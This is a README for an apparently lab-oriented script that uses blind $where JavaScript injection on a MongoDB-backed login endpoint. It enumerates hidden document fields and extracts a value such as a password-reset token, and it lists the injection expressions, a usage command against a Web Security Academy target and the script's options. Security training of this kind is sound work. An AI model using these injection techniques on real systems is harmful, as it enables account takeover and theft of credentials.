# unknown-fields

`nosql_unknown_fields.py` enumerates the **hidden fields** of a MongoDB
document and extracts a chosen field's value through `$where` JavaScript
injection on a login endpoint:

1. `Object.keys(this).length` — count the fields
2. `Object.keys(this)[i].match('^..')` — read each field name
3. `this.<field>.match('^..')` — read the field's value

Useful for stealing a value whose field name is unknown, such as a
password-reset token.

## Usage

```
python3 nosql_unknown_fields.py \
  --url https://TARGET.web-security-academy.net \
  --user carlos \
  --cookie YOUR_SESSION_COOKIE
```

See all options with `python3 nosql_unknown_fields.py --help`.

## Key options

| Option | Meaning |
|--------|---------|
| `--user` | Username to target (default `carlos`) |
| `--true-marker` | String present when a condition is TRUE (default `Account locked`) |
| `--token-hints` | Substrings that hint which field holds the token |
| `--token-field` | Skip auto-detection and extract this exact field |
| `--charset` | Characters tried (default `A-Z a-z 0-9 _`) |

If auto-detection picks the wrong field, re-run with `--token-field <name>`.

> ⚠️ Authorized use only.
